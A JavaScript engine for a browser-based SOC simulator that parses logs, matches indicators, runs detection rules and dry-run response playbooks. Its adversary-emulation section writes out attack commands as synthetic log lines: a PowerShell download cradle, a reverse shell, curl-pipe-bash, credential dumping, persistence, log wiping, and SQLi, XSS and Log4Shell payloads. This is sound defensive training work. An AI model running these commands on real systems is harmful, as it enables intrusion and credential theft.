/* SOC Simulator - in-browser engine for the GitHub Pages demo.
 *
 * A faithful JavaScript port of the Python pipeline (parsers -> threat intel -> detection engine
 * -> SOAR). It intercepts the dashboard's fetch('/api/...') and EventSource('/api/stream') calls,
 * so the exact same dashboard runs with no server. Rules, playbooks and IOCs are the real project
 * files, converted from YAML to JSON at build time. VAPT results are produced by the real Python
 * scanner in CI against the lab app. Browsers cannot open raw sockets, so live scanning is
 * disabled here.
 */
(function () {
  'use strict';
  const DATA = window.SOCSIM_DATA;                       // {rules, playbooks, iocs, scans, repo}
  const now = () => Date.now() / 1000;
  const uid = p => p + '-' + Math.random().toString(16).slice(2, 14).padEnd(12, '0');
  const asList = v => Array.isArray(v) ? v : [v];
  const SEV = { info: 0, low: 1, medium: 2, high: 3, critical: 4 };
  const sevAtLeast = (s, m) => (SEV[s] || 0) >= (SEV[m] || 0);
  const sleep = ms => new Promise(r => setTimeout(r, ms));

  // ------------------------------------------------------------------ bus
  const subs = [];
  const publish = (topic, data) => subs.forEach(fn => { try { fn(topic, data); } catch (e) { console.error(e); } });

  // ------------------------------------------------------------------ ip helpers
  const ip4 = s => { const p = String(s).split('.'); if (p.length !== 4 || p.some(x => !/^\d+$/.test(x) || +x > 255)) return null; return p.reduce((a, b) => (a * 256) + (+b), 0); };
  const inCidr = (ip, cidr) => { const [net, bits = '32'] = String(cidr).split('/'); const a = ip4(ip), n = ip4(net); if (a === null || n === null) return false; const b = +bits; if (b === 0) return true; const d = 2 ** (32 - b); return Math.floor(a / d) === Math.floor(n / d); };
  const INTERNAL = ['10.0.0.0/8', '172.16.0.0/12', '192.168.0.0/16', '127.0.0.0/8', '169.254.0.0/16', '100.64.0.0/10'];
  const isInternal = ip => INTERNAL.some(c => inCidr(ip, c));

  // ------------------------------------------------------------------ regex (Python -> JS)
  const reCache = new Map();
  function pyRe(p) {
    if (reCache.has(p)) return reCache.get(p);
    let src = String(p), flags = '';
    if (src.includes('(?i)')) { flags += 'i'; src = src.split('(?i)').join(''); }
    if (src.includes('(?m)')) { flags += 'm'; src = src.split('(?m)').join(''); }
    let r; try { r = new RegExp(src, flags); } catch (e) { console.warn('bad regex', p, e); r = /(?!)/; }
    reCache.set(p, r); return r;
  }

  // ------------------------------------------------------------------ parsers
  const SYSLOG = /^(?:<\d+>)?(?<ts>\w{3}\s+\d+\s[\d:]+|\d{4}-\d\d-\d\dT[\d:.+\-Z]+)\s+(?<host>\S+)\s+(?<prog>[\w\-/.]+)(?:\[(?<pid>\d+)\])?:\s*(?<msg>.*)$/;
  const SSH_FAIL = /Failed (?<method>password|publickey) for (?:invalid user )?(?<user>\S+) from (?<ip>[\d.:a-fA-F]+) port (?<port>\d+)/;
  const SSH_INVALID = /Invalid user (?<user>\S+) from (?<ip>[\d.:a-fA-F]+)/;
  const SSH_OK = /Accepted (?<method>password|publickey) for (?<user>\S+) from (?<ip>[\d.:a-fA-F]+) port (?<port>\d+)/;
  const SUDO = /^\s*(?<user>\S+) : (?:.*?;\s*)?TTY=(?<tty>\S+) ; PWD=(?<pwd>\S+) ; USER=(?<target>\S+) ; COMMAND=(?<cmd>.*)$/;
  const SUDO_FAIL = /(?<user>\S+) : (?:\d+ )?incorrect password attempts?/;
  const USERADD = /new user: name=(?<user>[^,]+)/;
  const COMBINED = /^(?<ip>[\d.:a-fA-F]+) \S+ (?<authuser>\S+) \[(?<ts>[^\]]+)\] "(?<method>[A-Z]+) (?<url>\S+)(?: (?<proto>[^"]*))?" (?<status>\d{3}) (?<bytes>\d+|-)(?: "(?<ref>[^"]*)" "(?<ua>[^"]*)")?/;
  const unquote = s => s.replace(/\+/g, ' ').replace(/%([0-9A-Fa-f]{2})/g, (m, h) => String.fromCharCode(parseInt(h, 16)));

  function kvFirewall(msg) {
    if (!msg.includes('SRC=') || !msg.includes('DST=')) return null;
    const kv = {}; for (const m of msg.matchAll(/(\w+)=(\S*)/g)) kv[m[1]] = m[2];
    const out = { event_type: 'network_connection', src_ip: kv.SRC, dst_ip: kv.DST, protocol: (kv.PROTO || '').toLowerCase(), action: /DROP|BLOCK|REJECT|DENY/i.test(msg) ? 'drop' : 'allow' };
    if (kv.DPT) out.dst_port = +kv.DPT; if (kv.SPT) out.src_port = +kv.SPT;
    return out;
  }
  function parseAuth(line) {
    const m = SYSLOG.exec(line); if (!m) return null;
    const msg = m.groups.msg, prog = m.groups.prog.split('/').pop(), base = { host: m.groups.host, service: prog };
    let s;
    if (prog === 'sshd') {
      if ((s = SSH_FAIL.exec(msg))) return { ...base, event_type: 'auth_failure', outcome: 'failure', user: s.groups.user, src_ip: s.groups.ip, src_port: +s.groups.port, auth_method: s.groups.method };
      if ((s = SSH_INVALID.exec(msg))) return { ...base, event_type: 'auth_invalid_user', outcome: 'failure', user: s.groups.user, src_ip: s.groups.ip };
      if ((s = SSH_OK.exec(msg))) return { ...base, event_type: 'auth_success', outcome: 'success', user: s.groups.user, src_ip: s.groups.ip, src_port: +s.groups.port, auth_method: s.groups.method };
    }
    if (prog === 'sudo') {
      if ((s = SUDO_FAIL.exec(msg))) { const c = SUDO.exec(msg); return { ...base, event_type: 'privilege_use', user: s.groups.user, outcome: 'failure', command_line: c ? c.groups.cmd : '' }; }
      if ((s = SUDO.exec(msg))) return { ...base, event_type: 'privilege_use', user: s.groups.user, target_user: s.groups.target, command_line: s.groups.cmd, outcome: 'success' };
    }
    if ((prog === 'useradd' || prog === 'adduser') && (s = USERADD.exec(msg))) return { ...base, event_type: 'user_created', user: s.groups.user };
    const fw = kvFirewall(msg); if (fw) return { ...base, ...fw };
    if (['bash', 'sh', 'zsh', 'auditd', 'audit', 'process'].includes(prog)) return { ...base, event_type: 'process_start', command_line: msg };
    return { ...base, event_type: 'syslog', message: msg };
  }
  function parseWeb(line) {
    const m = COMBINED.exec(line); if (!m) return null; const g = m.groups, st = +g.status;
    return { event_type: 'http_request', service: 'web', src_ip: g.ip, http_method: g.method, url: g.url, url_decoded: unquote(unquote(g.url)), status: st,
      bytes: g.bytes === '-' ? 0 : +g.bytes, referrer: g.ref || '', user_agent: g.ua || '', outcome: st < 400 ? 'success' : 'failure' };
  }
  const WIN = { 4624: ['auth_success', 'success'], 4625: ['auth_failure', 'failure'], 4688: ['process_start'], 4720: ['user_created'], 4732: ['group_member_added'],
    4728: ['group_member_added'], 1102: ['log_cleared'], 4698: ['scheduled_task_created'], 7045: ['service_installed'], 4672: ['special_privileges'], 10: ['process_access'], 3: ['network_connection'] };
  const WINMAP = { IpAddress: 'src_ip', TargetUserName: 'user', SubjectUserName: 'subject_user', NewProcessName: 'process', CommandLine: 'command_line', Computer: 'host',
    TargetImage: 'target_process', SourceImage: 'process', GroupName: 'group', DestinationIp: 'dst_ip', DestinationPort: 'dst_port', LogonType: 'logon_type',
    ServiceName: 'service_name', TaskName: 'task_name', ImagePath: 'command_line' };
  function parseJson(line) {
    let o; try { o = JSON.parse(line); } catch { return null; }
    if (!o || typeof o !== 'object' || Array.isArray(o)) return null;
    const out = {}; for (const [k, v] of Object.entries(o)) if (v === null || typeof v !== 'object') out[k] = v;
    const eid = o.EventID ?? o.event_id;
    if (eid != null) {
      out.event_id = +eid; const [t, oc] = WIN[+eid] || ['windows_event'];
      if (!('event_type' in out)) out.event_type = t; if (oc && !('outcome' in out)) out.outcome = oc;
      for (const [k, v] of Object.entries(WINMAP)) if (k in o && !(v in out)) out[v] = o[k];
      if (!('service' in out)) out.service = 'windows';
    }
    return out;
  }
  const PARSERS = { auth: parseAuth, syslog: parseAuth, firewall: parseAuth, web: parseWeb, json: parseJson };
  function parseLine(line, parser = 'auto', source) {
    line = line.replace(/[\r\n]+$/, ''); if (!line.trim()) return null;
    let f = null;
    if (parser === 'auto') { for (const n of ['json', 'web', 'auth']) { if ((f = PARSERS[n](line))) { parser = n; break; } } }
    else f = (PARSERS[parser] || parseAuth)(line);
    if (!f) f = { event_type: 'unparsed', message: line };
    return { id: uid('evt'), ts: now(), source: source || parser, raw: line, fields: f };
  }

  // ------------------------------------------------------------------ threat intel
  const intel = { ips: {}, cidrs: [], domains: {}, hashes: {} };
  function loadIocs() {
    Object.assign(intel, { ips: {}, cidrs: [], domains: {}, hashes: {} });
    for (const i of DATA.iocs) {
      const meta = [i.description, i.confidence];
      if (i.type === 'ip') intel.ips[i.value] = meta; else if (i.type === 'cidr') intel.cidrs.push([i.value, meta]);
      else if (i.type === 'domain') intel.domains[i.value.toLowerCase()] = meta; else if (i.type === 'hash') intel.hashes[i.value.toLowerCase()] = meta;
    }
  }
  function lookupIp(ip) { if (!ip) return null; if (intel.ips[ip]) return ['ip', ip, ...intel.ips[ip]]; for (const [c, m] of intel.cidrs) if (inCidr(ip, c)) return ['cidr', c, ...m]; return null; }
  function lookupDomain(text) {
    for (const d of String(text || '').toLowerCase().match(/\b((?:[a-z0-9-]+\.)+[a-z]{2,})\b/g) || []) {
      const p = d.split('.'); for (let i = 0; i < p.length - 1; i++) { const c = p.slice(i).join('.'); if (intel.domains[c]) return ['domain', c, ...intel.domains[c]]; }
    }
    return null;
  }
  function matchIoc(f) {
    let hit = lookupIp(String(f.src_ip || '')) || lookupIp(String(f.dst_ip || ''));
    if (!hit) for (const k of ['domain', 'query', 'url', 'command_line', 'referrer']) if (f[k] && (hit = lookupDomain(f[k]))) break;
    if (!hit) for (const k of ['md5', 'sha1', 'sha256', 'hash']) { const v = String(f[k] || '').toLowerCase(); if (intel.hashes[v]) { hit = ['hash', v, ...intel.hashes[v]]; break; } }
    if (!hit) return null;
    return { ioc_match: true, ioc_type: hit[0], ioc_value: hit[1], ioc_desc: hit[2], ioc_confidence: hit[3] };
  }
  function enrichIp(ip) {
    if (!ip || ip4(ip) === null) return { ip, valid: false };
    const hit = lookupIp(ip), score = hit ? hit[3] : 0;
    return { ip, private: isInternal(ip), ioc: hit ? { type: hit[0], value: hit[1], description: hit[2], confidence: hit[3] } : null,
      reputation_score: score, verdict: score >= 75 ? 'malicious' : score >= 40 ? 'suspicious' : 'unknown' };
  }

  // ------------------------------------------------------------------ store
  const db = { events: [], alerts: new Map(), cases: new Map(), scans: DATA.scans.map(s => s.scan), findings: DATA.scans.flatMap(s => s.findings) };
  const MAX_EVENTS = 5000;

  // ------------------------------------------------------------------ detection engine
  function cmp(op, actual, exp) {
    if (op === 'exists') return (actual != null) === !!exp;
    if (actual == null) return false;
    if (['gt', 'gte', 'lt', 'lte'].includes(op)) { const a = +actual, e = +exp; if (isNaN(a) || isNaN(e)) return false; return { gt: a > e, gte: a >= e, lt: a < e, lte: a <= e }[op]; }
    if (op === 'cidr') return inCidr(String(actual), String(exp));
    if (op === 're') return pyRe(exp).test(String(actual));
    const a = String(actual).toLowerCase(), e = String(exp).toLowerCase();
    if (op === 'contains') return a.includes(e); if (op === 'startswith') return a.startsWith(e); if (op === 'endswith') return a.endsWith(e);
    return a === e;
  }
  function matchBlock(block, f) {
    for (const [key, exp] of Object.entries(block || {})) {
      if (key === 'not') { if (matchBlock(exp, f)) return false; continue; }
      if (key === 'any') { if (!exp.some(b => matchBlock(b, f))) return false; continue; }
      const [name, op = 'eq'] = key.split('|');
      if (!asList(exp).some(e => cmp(op, f[name], e))) return false;
    }
    return true;
  }
  function mkRule(d) {
    const agg = d.aggregate || null, seq = d.sequence || null;
    const src = agg || d;
    return { raw: d, id: d.id, title: d.title || d.id, description: d.description || '', severity: d.severity || 'medium', mitre: d.mitre || [], tags: d.tags || [],
      enabled: d.enabled !== false, match: d.match || {}, agg, sequence: seq, type: seq ? 'correlation' : agg ? 'aggregate' : 'match',
      group_by: asList((agg && agg.group_by) || d.group_by || ['src_ip']), window: +(src.window ?? 60), cooldown: +(src.cooldown ?? (agg ? (src.window ?? 60) : 120)), hits: 0 };
  }
  const engine = { rules: [], windows: new Map(), open: new Map(), seq: new Map() };
  const render = (t, f) => String(t).replace(/\{(\w+)\}/g, (m, k) => k in f && f[k] != null ? (Array.isArray(f[k]) ? JSON.stringify(f[k]) : String(f[k])) : '?');

  function emit(rule, key, f, ids, extra) {
    const t = now(), okey = rule.id + '|' + key.join('|'), ex = engine.open.get(okey);
    if (ex && t - ex[1] < rule.cooldown) {
      const a = ex[0]; a.fields.count = (a.fields.count || 1) + 1; a.fields.last_seen = t;
      a.event_ids = [...a.event_ids, ...ids.filter(i => !a.event_ids.includes(i))].slice(-100);
      engine.open.set(okey, [a, t]); onAlert(a, false); return a;
    }
    const af = {};
    for (const g of rule.group_by) if (f[g] != null) af[g] = f[g];
    for (const k of ['src_ip', 'dst_ip', 'user', 'host', 'url', 'command_line', 'dst_port', 'process']) if (f[k] != null && !(k in af)) af[k] = f[k];
    Object.assign(af, extra || {}, { count: 1, first_seen: t, last_seen: t });
    const a = { id: uid('alr'), ts: t, rule_id: rule.id, title: render(rule.title, af), severity: rule.severity, description: render(rule.description, af),
      mitre: [...rule.mitre], event_ids: ids.slice(-100), fields: af, enrichment: {}, actions: [], status: 'new', notes: [] };
    rule.hits++; engine.open.set(okey, [a, t]); onAlert(a, true); return a;
  }
  function processEvent(ev) {
    const f = ev.fields;
    for (const r of engine.rules) {
      if (!r.enabled) continue;
      if (r.type === 'correlation') { advance(r, f, ev.id, 'event'); continue; }
      if (!matchBlock(r.match, f)) continue;
      const key = r.group_by.map(g => String(f[g] ?? ''));
      if (r.type === 'match') { emit(r, key, f, [ev.id]); continue; }
      const wk = r.id + '|' + key.join('|'); if (!engine.windows.has(wk)) engine.windows.set(wk, []);
      const win = engine.windows.get(wk), df = r.agg.distinct;
      win.push([ev.ts, ev.id, df ? f[df] : null]);
      while (win.length && win[0][0] < ev.ts - r.window) win.shift();
      const vals = df ? [...new Set(win.map(w => w[2]).filter(v => v != null).map(String))] : null;
      const value = df ? vals.length : win.length;
      if (value >= +(r.agg.threshold ?? 5)) {
        const extra = { observed: value, window_s: r.window }; if (df) extra['distinct_' + df] = vals.sort().slice(0, 50);
        emit(r, key, f, win.map(w => w[1]), extra);
      }
    }
  }
  function processAlert(a) { for (const r of engine.rules) if (r.enabled && r.type === 'correlation') advance(r, a.fields, a.id, 'alert', a.rule_id); }
  function advance(r, f, itemId, kind, ruleId) {
    const join = r.raw.join || 'src_ip', jv = f[join]; if (jv == null) return;
    const sk = r.id + '|' + jv, t = now(); let st = engine.seq.get(sk);
    if (st && t - st[1] > r.window) st = null;
    const idx = st ? st[0] : 0, steps = r.sequence;
    const ok = s => s.rule ? (kind === 'alert' && asList(s.rule).includes(ruleId)) : (kind === 'event' && matchBlock(s.match || {}, f));
    if (ok(steps[idx])) {
      const ids = [...(st ? st[2] : []), itemId], start = st ? st[1] : t;
      if (idx + 1 === steps.length) { engine.seq.delete(sk); emit(r, [String(jv)], { ...f, [join]: jv }, ids, { chain: steps.map(s => s.rule || 'event') }); }
      else engine.seq.set(sk, [idx + 1, start, ids]);
    } else if (idx > 0 && kind === 'alert' && ok(steps[0])) engine.seq.set(sk, [1, t, [itemId]]);
  }
  function loadRules() { engine.rules = DATA.rules.map(mkRule); }

  // ------------------------------------------------------------------ SOAR
  const soar = { blocked: {}, dry_run: true };
  function triggers(pb, a) {
    const t = pb.trigger || {};
    if (t.rule_ids && !t.rule_ids.includes(a.rule_id)) return false;
    if (t.rule_prefix && !t.rule_prefix.some(p => a.rule_id.startsWith(p))) return false;
    if (t.min_severity && !sevAtLeast(a.severity, t.min_severity)) return false;
    if (t.mitre) { const have = new Set([...a.mitre, ...a.mitre.map(m => m.split('.')[0])]); if (!t.mitre.some(m => have.has(m))) return false; }
    return true;
  }
  function cond(c, a) {
    if (c.verdict_in && !c.verdict_in.includes((a.enrichment.src_ip || {}).verdict)) return false;
    if (c.severity_at_least && !sevAtLeast(a.severity, c.severity_at_least)) return false;
    if ('external_ip' in c) { const ip = a.fields.src_ip; if (ip == null || (!isInternal(ip)) !== c.external_ip) return false; }
    return true;
  }
  const prio = s => ({ critical: 'P1', high: 'P2', medium: 'P3' })[s] || 'P4';
  const sla = s => ({ critical: 15, high: 60, medium: 240 })[s] || 1440;
  const ACTIONS = {
    enrich_ip(a, w) { const fld = w.field || 'src_ip', ip = a.fields[fld]; if (!ip) return { status: 'skipped', detail: 'no ' + fld };
      const i = enrichIp(String(ip)); a.enrichment[fld] = i; return { status: 'ok', detail: `${ip}: verdict=${i.verdict} score=${i.reputation_score}` }; },
    collect_context(a, w) { const fld = w.field || 'src_ip', v = a.fields[fld]; if (!v) return { status: 'skipped', detail: 'no ' + fld };
      const rel = [...db.alerts.values()].filter(x => x.fields[fld] === v && x.id !== a.id).sort((x, y) => y.ts - x.ts);
      a.enrichment.related_alerts = rel.slice(0, w.limit || 20).map(x => ({ id: x.id, title: x.title, severity: x.severity }));
      return { status: 'ok', detail: `${rel.length} related alerts for ${fld}=${v}` }; },
    block_ip(a, w) { const ip = a.fields[w.field || 'src_ip']; if (!ip) return { status: 'skipped', detail: 'no ip' };
      if (inCidr(ip, '127.0.0.0/8')) return { status: 'skipped', detail: `${ip} is protected (allowlisted)` };
      if (soar.blocked[ip] > now()) return { status: 'skipped', detail: `${ip} already blocked` };
      const d = w.duration || 3600; soar.blocked[ip] = now() + d;
      return { status: 'dry_run', detail: `would run: iptables -I INPUT -s ${ip} -j DROP (expires ${d}s); added to blocklist` }; },
    disable_user(a, w) { const u = a.fields[w.field || 'user']; if (!u) return { status: 'skipped', detail: 'no user' };
      if (u === 'root' || u === 'Administrator') return { status: 'skipped', detail: `refusing to disable built-in ${u}; manual action required` };
      return { status: 'dry_run', detail: `would run: usermod -L ${u}  # or: Disable-ADAccount -Identity ${u}` }; },
    isolate_host(a, w) { const h = a.fields[w.field || 'host']; if (!h) return { status: 'skipped', detail: 'no host' };
      return { status: 'dry_run', detail: `would call EDR network-containment API for host ${h}` }; },
    create_case(a, w) {
      const sev = a.severity, k = ['src_ip', 'host', 'user'].find(x => a.fields[x]), entity = k ? [k, a.fields[k]] : null;
      if (entity) for (const c of db.cases.values()) {
        if (c.status !== 'closed' && c.entity && c.entity[0] === entity[0] && c.entity[1] === entity[1] && now() - c.ts < 7200) {
          if (!c.alert_ids.includes(a.id)) {
            c.alert_ids.push(a.id); c.mitre = [...new Set([...c.mitre, ...a.mitre])].sort();
            if (SEV[sev] > SEV[c.severity]) { c.severity = sev; c.priority = prio(sev); c.sla_minutes = sla(sev); }
            c.timeline.push({ ts: now(), text: `linked ${a.rule_id}: ${a.title}` }); publish('case', c);
          }
          a.enrichment.case_id = c.id; return { status: 'ok', detail: `linked to existing ${c.id} (${entity[0]}=${entity[1]})` };
        }
      }
      const c = { id: 'CASE-' + Math.random().toString(16).slice(2, 8).toUpperCase(), ts: now(), status: 'open', title: a.title, severity: sev,
        priority: w.priority || prio(sev), assignee: w.assignee || 'soc-tier1', alert_ids: [a.id], mitre: [...a.mitre], entity, sla_minutes: sla(sev),
        timeline: [{ ts: now(), text: `opened from ${a.rule_id}` }] };
      db.cases.set(c.id, c); a.enrichment.case_id = c.id; publish('case', c);
      return { status: 'ok', detail: `${c.id} ${c.priority} assigned to ${c.assignee}, SLA ${c.sla_minutes}m` }; },
    notify() { return { status: 'ok', detail: 'demo: would POST to Slack/Teams webhook' }; },
    set_status(a, w) { a.status = w.status || 'investigating'; return { status: 'ok', detail: `status -> ${a.status}` }; },
    escalate(a, w) { const to = w.to || 'critical', old = a.severity; if (SEV[to] > SEV[old]) { a.severity = to; return { status: 'ok', detail: `severity ${old} -> ${to}` }; } return { status: 'skipped', detail: 'already at or above' }; },
  };
  function runPlaybooks(a) {
    for (const pb of DATA.playbooks) {
      if (pb.enabled === false || !triggers(pb, a)) continue;
      setTimeout(() => {
        for (const step of pb.steps || []) {
          if (step.if && !cond(step.if, a)) continue;
          const fn = ACTIONS[step.action]; let res;
          try { res = fn ? fn(a, step.with || {}) : { status: 'error', detail: 'unknown action' }; } catch (e) { res = { status: 'error', detail: String(e) }; }
          const entry = { ts: now(), playbook: pb.id, action: step.action, ...res };
          a.actions.push(entry); publish('action', { alert_id: a.id, ...entry });
        }
      }, 0);
    }
  }

  // ------------------------------------------------------------------ pipeline
  function onAlert(a, isNew) {
    if (isNew) db.alerts.set(a.id, a);
    publish('alert', { ...a, _new: isNew });
    if (isNew) { processAlert(a); runPlaybooks(a); }
  }
  function ingest(line, parser, source) {
    const ev = parseLine(line, parser, source); if (!ev) return null;
    const ioc = matchIoc(ev.fields); if (ioc) Object.assign(ev.fields, ioc);
    db.events.push(ev); if (db.events.length > MAX_EVENTS) db.events.splice(0, db.events.length - MAX_EVENTS);
    publish('event', ev); processEvent(ev); return ev;
  }

  // ------------------------------------------------------------------ adversary emulation (port of scenarios.py)
  const pick = a => a[Math.floor(Math.random() * a.length)];
  const rint = (a, b) => a + Math.floor(Math.random() * (b - a + 1));
  const ATT = ['203.0.113.66', '198.51.100.77', '192.0.2.5', '203.0.113.140', '198.51.100.23'];
  const USERS = ['root', 'admin', 'oracle', 'postgres', 'ubuntu', 'test', 'git', 'deploy', 'jenkins', 'user'];
  const UAS = { normal: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36', sqlmap: 'sqlmap/1.8.2#stable (https://sqlmap.org)',
    gobuster: 'gobuster/3.6', nikto: 'Mozilla/5.00 (Nikto/2.5.0)', curl: 'curl/8.5.0' };
  const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
  const p2 = n => String(n).padStart(2, '0');
  const sysTs = () => { const d = new Date(); return `${MON[d.getMonth()]} ${String(d.getDate()).padStart(2, ' ')} ${p2(d.getHours())}:${p2(d.getMinutes())}:${p2(d.getSeconds())}`; };
  const webTs = () => { const d = new Date(); return `${p2(d.getUTCDate())}/${MON[d.getUTCMonth()]}/${d.getUTCFullYear()}:${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())} +0000`; };
  const b64le = s => btoa(Array.from(s).map(c => c + '\0').join(''));

  class Sim {
    constructor(delay, src) { this.delay = delay; this.src = src; }
    async e(line, parser) { ingest(line, parser, this.src); if (this.delay) await sleep(this.delay * 1000 * (0.5 + Math.random())); }
    ssh(msg, host = 'srv-web-01') { return this.e(`${sysTs()} ${host} sshd[${rint(1000, 65000)}]: ${msg}`, 'auth'); }
    sys(prog, msg, host = 'srv-web-01') { return this.e(`${sysTs()} ${host} ${prog}[${rint(1000, 65000)}]: ${msg}`, 'auth'); }
    web(ip, m, path, st, ua = 'normal', size) { return this.e(`${ip} - - [${webTs()}] "${m} ${path} HTTP/1.1" ${st} ${size ?? rint(200, 9000)} "-" "${UAS[ua] || ua}"`, 'web'); }
    fw(src, dst, dpt, act = 'DROP', host = 'fw-edge-01') { return this.e(`${sysTs()} ${host} kernel: [UFW ${act}] IN=eth0 OUT= SRC=${src} DST=${dst} LEN=60 PROTO=TCP SPT=${rint(30000, 65000)} DPT=${dpt} WINDOW=1024 SYN`, 'auth'); }
    win(id, host, kw) { return this.e(JSON.stringify({ EventID: id, Computer: host, TimeCreated: new Date().toISOString(), Channel: 'Security', ...kw }), 'json'); }

    async ssh_bruteforce(ip, success = true, host = 'srv-web-01') {
      ip = ip || pick(ATT);
      for (let i = 0; i < 14; i++) { const u = pick(USERS);
        if (Math.random() < 0.3) await this.ssh(`Invalid user ${u} from ${ip} port ${rint(30000, 65000)}`, host);
        await this.ssh(`Failed password for ${['root', 'admin'].includes(u) ? '' : 'invalid user '}${u} from ${ip} port ${rint(30000, 65000)} ssh2`, host); }
      if (success) await this.ssh(`Accepted password for admin from ${ip} port ${rint(30000, 65000)} ssh2`, host);
    }
    async port_scan(ip, target = '10.0.0.10') {
      ip = ip || pick(ATT);
      const ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1723, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 27017, 2375, 11211].sort(() => Math.random() - 0.5).slice(0, 24);
      for (const p of ports) await this.fw(ip, target, p, [22, 80, 443].includes(p) ? 'ALLOW' : 'BLOCK');
      for (let h = 2; h < 26; h++) await this.fw(ip, `10.0.1.${h}`, 445, 'BLOCK');
    }
    async web_attack(ip) {
      ip = ip || pick(ATT);
      for (const p of ['/admin', '/backup', '/.git/HEAD', '/.env', '/wp-admin', '/phpmyadmin', '/test', '/old', '/dev', '/api/v1', '/config', '/uploads', '/server-status',
        '/.aws/credentials', '/debug', '/console', '/actuator/env', '/db.sql', '/backup.zip', '/staging', '/tmp', '/private', '/.svn/entries', '/web.config'])
        await this.web(ip, 'GET', p, ['/admin', '/.git/HEAD'].includes(p) ? 200 : 404, 'gobuster', 0);
      for (const [path, st, ua] of [['/products.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--', 500, 'sqlmap'], ['/products.php?id=1%20AND%20SLEEP(5)', 200, 'sqlmap'],
        ['/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E', 200, 'normal'], ['/view?file=../../../../etc/passwd', 200, 'curl'], ['/ping?host=127.0.0.1;cat%20/etc/passwd', 200, 'curl'],
        ['/api/login?user=${jndi:ldap://198.51.100.23:1389/a}', 400, 'curl'], ['/uploads/shell.php?cmd=id', 200, 'curl']]) await this.web(ip, 'GET', path, st, ua);
      for (let i = 0; i < 12; i++) await this.web(ip, 'POST', '/login', 401, 'curl', 120);
    }
    async windows_intrusion(ip, host = 'WS-FIN-07') {
      ip = ip || pick(ATT);
      for (let i = 0; i < 10; i++) await this.win(4625, host, { TargetUserName: pick(['administrator', 'jsmith', 'svc_backup']), IpAddress: ip, LogonType: 10, Status: '0xC000006D' });
      await this.win(4624, host, { TargetUserName: 'jsmith', IpAddress: ip, LogonType: 10 });
      const enc = b64le("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')");
      await this.win(4688, host, { NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: `powershell.exe -nop -w hidden -enc ${enc}`, SubjectUserName: 'jsmith' });
      for (const c of ['whoami /all', 'net user /domain', 'net group "Domain Admins" /domain', 'ipconfig /all', 'nltest /dclist:corp', 'systeminfo'])
        await this.win(4688, host, { NewProcessName: 'C:\\Windows\\System32\\cmd.exe', CommandLine: `cmd.exe /c ${c}`, SubjectUserName: 'jsmith' });
      await this.win(4688, host, { NewProcessName: 'C:\\Windows\\System32\\certutil.exe', CommandLine: 'certutil.exe -urlcache -split -f http://198.51.100.23/m.exe C:\\Users\\Public\\m.exe' });
      await this.win(10, host, { SourceImage: 'C:\\Users\\Public\\m.exe', TargetImage: 'C:\\Windows\\System32\\lsass.exe', GrantedAccess: '0x1010' });
      await this.win(4688, host, { NewProcessName: 'C:\\Users\\Public\\m.exe', CommandLine: 'm.exe "privilege::debug" "sekurlsa::logonpasswords" exit' });
      await this.win(4720, host, { TargetUserName: 'svc_update', SubjectUserName: 'jsmith' });
      await this.win(4732, host, { TargetUserName: 'svc_update', GroupName: 'Administrators', SubjectUserName: 'jsmith' });
      await this.win(7045, host, { ServiceName: 'WinUpdateSvc', ImagePath: 'cmd.exe /c powershell -w hidden -c iex(gc C:\\Users\\Public\\p.txt)' });
      await this.win(4688, host, { NewProcessName: 'C:\\Tools\\PsExec64.exe', CommandLine: 'PsExec64.exe \\\\DC-01 -s cmd.exe' });
      await this.win(1102, host, { SubjectUserName: 'jsmith' });
    }
    async linux_privesc(host = 'srv-web-01', user = 'www-data') {
      for (let i = 0; i < 4; i++) await this.sys('sudo', `${user} : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND=/bin/bash`, host);
      await this.sys('sudo', '   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow', host);
      await this.sys('bash', 'curl -s http://198.51.100.23/x.sh | bash', host);
      await this.sys('bash', 'bash -i >& /dev/tcp/198.51.100.23/4444 0>&1', host);
      await this.fw('10.0.0.10', '198.51.100.23', 4444, 'ALLOW');
      await this.sys('bash', "(crontab -l; echo '*/5 * * * * curl -s http://evil-c2.example/b | sh') | crontab -", host);
      await this.sys('bash', 'echo ssh-ed25519 AAAA...attacker >> /root/.ssh/authorized_keys', host);
      await this.sys('useradd', 'new user: name=sysadm, UID=0, GID=0, home=/root, shell=/bin/bash', host);
      await this.sys('bash', 'history -c && truncate -s 0 /var/log/auth.log', host);
    }
    async c2_beacon(hip = '10.0.0.23', n = 8) {
      for (let i = 0; i < n; i++) await this.fw(hip, '198.51.100.23', 443, 'ALLOW');
      await this.e(JSON.stringify({ event_type: 'dns_query', src_ip: hip, query: 'a1b2c3.evil-c2.example', host: 'dns-01', service: 'dns' }), 'json');
      await this.fw(hip, '198.51.100.23', 4444, 'ALLOW');
    }
    async benign(n = 40) {
      const internal = Array.from({ length: 40 }, (_, i) => `10.0.0.${i + 20}`);
      const pages = ['/', '/index.html', '/products', '/about', '/contact', '/static/app.js', '/api/v1/items?page=2', '/login'];
      for (let i = 0; i < n; i++) { const r = Math.random();
        if (r < 0.6) await this.web(pick([...internal, '93.184.216.34', '151.101.1.69']), 'GET', pick(pages), pick([200, 200, 200, 304]));
        else if (r < 0.75) await this.ssh(`Accepted publickey for deploy from ${pick(internal)} port ${rint(30000, 65000)} ssh2`);
        else if (r < 0.85) await this.win(4624, 'WS-HR-02', { TargetUserName: 'alice', IpAddress: pick(internal), LogonType: 2 });
        else await this.fw(pick(internal), '10.0.0.10', pick([80, 443]), 'ALLOW'); }
    }
    async apt_campaign() {
      const a = '198.51.100.77';
      await this.benign(15); await this.port_scan(a); await this.web_attack(a); await this.ssh_bruteforce(a, true);
      await this.linux_privesc(); await this.c2_beacon(); await this.windows_intrusion(a); await this.benign(10);
    }
  }
